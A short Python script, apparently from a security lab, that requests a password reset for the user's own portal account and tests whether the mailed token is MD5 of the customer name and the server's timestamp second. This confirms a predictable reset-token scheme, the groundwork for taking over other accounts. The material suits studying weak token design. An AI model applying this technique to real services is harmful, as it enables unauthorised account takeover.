#!/usr/bin/python3 -I
# reset-recipe.py <customer> <mode>: ask for a reset of your own account, then test one guess at how its token is made.
import os, sys; sys.path.insert(0, os.path.dirname(os.path.realpath(__file__)))
from portal_reset import Mailbox, args, ask_reset, md5
customer, mode = args("reset-recipe.py <customer> <mode>")
mailbox = Mailbox(customer)                       # your own mailbox: you are a customer too
second = ask_reset(customer, mode)                # the portal's Date header, in Unix seconds
token = mailbox.new_tokens(mode, 1)[0]            # the token in the link it just mailed you
print("portal answered at second %d\ntoken in the mail: %s" % (second, token))
for s in range(second - 2, second + 3):           # the guess: MD5 of the name and the second
    if md5("%s:%d" % (customer, s)) == token: sys.exit(print('token = md5("%s:%d")  ✓' % (customer, s)))
print("no match")
